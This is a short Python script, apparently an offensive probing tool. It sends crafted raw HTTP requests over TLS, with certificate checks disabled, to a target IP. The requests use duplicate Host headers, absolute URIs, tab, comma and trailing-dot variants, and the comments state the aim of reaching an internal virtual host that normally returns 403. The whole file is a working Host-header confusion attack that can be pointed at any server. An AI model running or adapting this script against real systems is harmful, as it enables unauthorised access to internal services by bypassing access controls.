import socket, ssl, sys
def send(ip, sni, data, tmo=8):
    try:
        s=socket.create_connection((ip,443),timeout=tmo)
        ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
        s=ctx.wrap_socket(s,server_hostname=sni)
        s.sendall(data); s.settimeout(tmo)
        out=b''
        try:
            while len(out)<3000:
                b=s.recv(3000)
                if not b: break
                out+=b
        except Exception: pass
        s.close(); return out
    except Exception as e: return ('ERR '+repr(e)).encode()
ip=sys.argv[1]
good=sys.argv[2]   # a vhost that does NOT 403
bad=sys.argv[3]    # host we'd like to reach (internal)
C={
 'host_port': ('GET / HTTP/1.1\r\nHost: %s:443\r\n\r\n'%good),
 'host_upper': ('GET / HTTP/1.1\r\nHost: %s\r\n\r\n'%good.upper()),
 'host_dot': ('GET / HTTP/1.1\r\nHost: %s.\r\n\r\n'%good),
 'two_hosts_badfirst': ('GET / HTTP/1.1\r\nHost: %s\r\nHost: %s\r\n\r\n'%(bad,good)),
 'two_hosts_goodfirst': ('GET / HTTP/1.1\r\nHost: %s\r\nHost: %s\r\n\r\n'%(good,bad)),
 'abs_uri_bad': ('GET https://%s/ HTTP/1.1\r\nHost: %s\r\n\r\n'%(bad,good)),
 'abs_uri_bad2': ('GET https://%s/ HTTP/1.1\r\nHost: %s\r\n\r\n'%(bad,bad)),
 'host_tab': ('GET / HTTP/1.1\r\nHost:\t%s\r\n\r\n'%good),
 'host_space_colon': ('GET / HTTP/1.1\r\nHost : %s\r\n\r\n'%good),
 'host_comma': ('GET / HTTP/1.1\r\nHost: %s,%s\r\n\r\n'%(good,bad)),
}
sni=sys.argv[4] if len(sys.argv)>4 else good
for k,v in C.items():
    r=send(ip,sni,v.encode())
    line=r.split(b'\r\n')[0].decode('latin1')
    body=r.split(b'\r\n\r\n',1)[-1][:70].decode('latin1').replace('\r',' ').replace('\n',' ')
    print(k,'->',line,'|',body)
